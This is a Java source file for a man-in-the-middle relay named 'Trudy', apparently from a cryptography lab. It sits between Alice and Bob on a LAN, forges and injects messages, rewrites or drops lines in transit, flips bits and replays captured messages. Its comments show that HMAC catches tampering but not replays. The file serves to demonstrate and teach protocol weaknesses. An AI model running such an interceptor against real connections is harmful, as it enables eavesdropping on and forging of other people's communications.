package com.herrcult69.metm;

import java.io.BufferedReader;
import java.io.IOException;
import java.io.InputStreamReader;
import java.io.PrintWriter;
import java.net.ConnectException;
import java.net.ServerSocket;
import java.net.Socket;

public class BareboneTrudy {
    private static final String TAG = "Trudy";
    private static final String END = "EOF END";

    // live attack state, toggled from Trudy's keyboard
    private static volatile String findText = null;      // /replace a=b
    private static volatile String replaceText = null;
    private static volatile String dropText = null;      // /drop xyz
    private static volatile boolean bitflipNext = false; // /bitflip

    // Last line pump() saw in each direction, for /replay. Against BarebonePeer (plaintext)
    // this just re-sends a line Bob/Alice already saw. The interesting case is running this
    // same unmodified class against EncryptedAlice/EncryptedBob instead: the replayed line is
    // still valid ciphertext+HMAC (Trudy never touched it), so it decrypts and displays again
    // with no "*** TAMPER DETECTED ***" - proving AES+HMAC alone doesn't stop a replay, because
    // there's no sequence number in the authenticated payload (see implementation-plan.md Step 2).
    private static volatile String lastAliceToBob = null;
    private static volatile String lastBobToAlice = null;

    public static void main(String[] args) throws IOException {
        int listenPort = args.length > 0 ? Integer.parseInt(args[0]) : 6000;   // iptables REDIRECTs here
        String bobHost = args.length > 1 ? args[1] : "192.168.0.152";          // real Bob
        int bobPort    = args.length > 2 ? Integer.parseInt(args[2]) : 9000;

        try (ServerSocket server = new ServerSocket(listenPort)) {
            Log.info(TAG, "listening on " + listenPort + "; will relay to real Bob at "
                    + bobHost + ":" + bobPort);
            Socket alice = server.accept();
            Log.info(TAG, "Alice connected from " + alice.getRemoteSocketAddress());
            Socket bob = connectToBob(bobHost, bobPort);
            Log.info(TAG, "connected onward to Bob at " + bob.getRemoteSocketAddress());

            PrintWriter toAlice = new PrintWriter(alice.getOutputStream(), true);
            PrintWriter toBob   = new PrintWriter(bob.getOutputStream(), true);
            BufferedReader fromAlice = new BufferedReader(new InputStreamReader(alice.getInputStream()));
            BufferedReader fromBob   = new BufferedReader(new InputStreamReader(bob.getInputStream()));

            // Two independent directions, because either side may speak at any time.
            Thread a2b = new Thread(() -> pump("Alice->Bob", fromAlice, toBob, true), "a2b");
            Thread b2a = new Thread(() -> pump("Bob->Alice", fromBob, toAlice, false), "b2a");
            a2b.setDaemon(true);
            b2a.setDaemon(true);
            a2b.start();
            b2a.start();

            operatorConsole(toAlice, toBob);   // Trudy's keyboard: forge lines
        }
    }

    /**
     * Connects to the real Bob, retrying if he isn't accepting yet. Right after the
     * attack starts, the pre-spoof Alice<->Bob connection is often still alive, and
     * Bob's listening socket (if not closed promptly on his side) can silently queue
     * this connection into a backlog nobody will ever accept() - it then gets RST the
     * moment that stale process exits. Retrying on refusal means we only succeed once
     * the wrapper script's fresh Bob process is actually calling accept() again.
     */
    private static Socket connectToBob(String bobHost, int bobPort) throws IOException {
        while (true) {
            try {
                return new Socket(bobHost, bobPort);
            } catch (ConnectException e) {
                Log.info(TAG, "Bob not accepting yet at " + bobHost + ":" + bobPort
                        + " (" + e.getMessage() + "), retrying in 1s...");
                try {
                    Thread.sleep(1000);
                } catch (InterruptedException ie) {
                    Thread.currentThread().interrupt();
                    throw new IOException("interrupted while waiting for Bob", ie);
                }
            }
        }
    }

    /** Relay one direction. 'peerOut' is the far side we forward to. 'aliceToBob' says which
     *  of lastAliceToBob/lastBobToAlice this direction's captures should be stored in, for /replay. */
    private static void pump(String dir, BufferedReader in, PrintWriter peerOut, boolean aliceToBob) {
        try {
            String line;
            while ((line = in.readLine()) != null) {
                if (line.equals(END)) {
                    Log.info(TAG, dir + ": EOF END seen, closing");
                    synchronized (peerOut) { peerOut.println(END); }
                    break;
                }
                // DROP: swallow silently, neither side is told.
                if (dropText != null && line.contains(dropText)) {
                    Log.info(TAG, dir + ": DROPPED (" + line + ")");
                    continue;
                }
                // TAMPER: rewrite in flight.
                String out = line;
                if (findText != null && line.contains(findText)) {
                    out = line.replace(findText, replaceText);
                    Log.info(TAG, dir + ": TAMPERED \"" + line + "\" -> \"" + out + "\"");
                } else {
                    Log.info(TAG, dir + ": " + line);
                }

                // BITFLIP (one-shot, /bitflip): flips the low bit of the first character of
                // the line before forwarding. Against BarebonePeer this just corrupts the
                // text visibly. Against EncryptedAlice/EncryptedBob (run this same class
                // unmodified between them) the line is Base64 ciphertext+HMAC: flipping any
                // bit changes the decoded bytes, the HMAC check on the far side fails, and
                // the receiver logs "*** TAMPER DETECTED ***" and drops the line instead of
                // displaying it - proof the MAC is doing its job (implementation-plan.md Step 1).
                if (bitflipNext && !out.isEmpty()) {
                    char[] chars = out.toCharArray();
                    chars[0] = (char) (chars[0] ^ 1);
                    out = new String(chars);
                    bitflipNext = false;
                    Log.info(TAG, dir + ": BITFLIPPED first char before forwarding");
                }

                if (aliceToBob) {
                    lastAliceToBob = out;
                } else {
                    lastBobToAlice = out;
                }

                synchronized (peerOut) { peerOut.println(out); }
            }
        } catch (IOException e) {
            Log.error(TAG, dir + ": " + e);
        }
        System.exit(0);
    }

    /** Trudy's own keyboard: inject forged lines into either side. */
    private static void operatorConsole(PrintWriter toAlice, PrintWriter toBob) throws IOException {
        BufferedReader k = new BufferedReader(new InputStreamReader(System.in));
        help();
        String cmd;
        while ((cmd = k.readLine()) != null) {
            if (cmd.startsWith("/toalice ")) {
                String text = cmd.substring("/toalice ".length());
                synchronized (toAlice) { toAlice.println(text); }
                Log.info(TAG, "INJECTED to Alice (as Bob): " + text);
            } else if (cmd.startsWith("/tobob ")) {
                String text = cmd.substring("/tobob ".length());
                synchronized (toBob) { toBob.println(text); }
                Log.info(TAG, "INJECTED to Bob (as Alice): " + text);
            } else if (cmd.startsWith("/replace ")) {
                String body = cmd.substring("/replace ".length());
                int eq = body.indexOf('=');
                if (eq > 0) {
                    findText = body.substring(0, eq);
                    replaceText = body.substring(eq + 1);
                    Log.info(TAG, "tamper ON: \"" + findText + "\" -> \"" + replaceText + "\"");
                } else {
                    Log.info(TAG, "usage: /replace find=replacement");
                }
            } else if (cmd.equals("/noreplace")) {
                findText = null;
                replaceText = null;
                Log.info(TAG, "tamper OFF");
            } else if (cmd.startsWith("/drop ")) {
                dropText = cmd.substring("/drop ".length());
                Log.info(TAG, "drop ON for lines containing: " + dropText);
            } else if (cmd.equals("/nodrop")) {
                dropText = null;
                Log.info(TAG, "drop OFF");
            } else if (cmd.equals("/bitflip")) {
                // Expected outcome: against EncryptedAlice/EncryptedBob, Bob's (or Alice's)
                // terminal logs "*** TAMPER DETECTED ***" for the very next line relayed in
                // either direction, and the message never displays. Against BareboneAlice/
                // BareboneBob it just shows up corrupted - there's no integrity check to catch it.
                bitflipNext = true;
                Log.info(TAG, "bitflip ARMED: will corrupt the next line relayed in either direction");
            } else if (cmd.equals("/replay")) {
                // Expected outcome: re-sends whatever Trudy last relayed in each direction.
                // Against EncryptedAlice/EncryptedBob this is NOT caught - the HMAC was valid
                // the first time and still is, so the same plaintext is displayed a second
                // time with no tamper warning. That's the vulnerability Step 2 demonstrates:
                // AES+HMAC authenticates a message's content, not its freshness.
                if (lastAliceToBob != null) {
                    synchronized (toBob) { toBob.println(lastAliceToBob); }
                    Log.info(TAG, "REPLAYED last Alice->Bob line to Bob");
                }
                if (lastBobToAlice != null) {
                    synchronized (toAlice) { toAlice.println(lastBobToAlice); }
                    Log.info(TAG, "REPLAYED last Bob->Alice line to Alice");
                }
                if (lastAliceToBob == null && lastBobToAlice == null) {
                    Log.info(TAG, "nothing captured yet to replay");
                }
            } else if (cmd.equals("/help")) {
                help();
            } else {
                Log.info(TAG, "unknown command; /help for the list");
            }
        }
    }

    private static void help() {
        Log.info(TAG, "commands: /toalice <msg>  /tobob <msg>  /replace a=b  "
                + "/noreplace  /drop x  /nodrop  /bitflip  /replay  /help");
    }
}
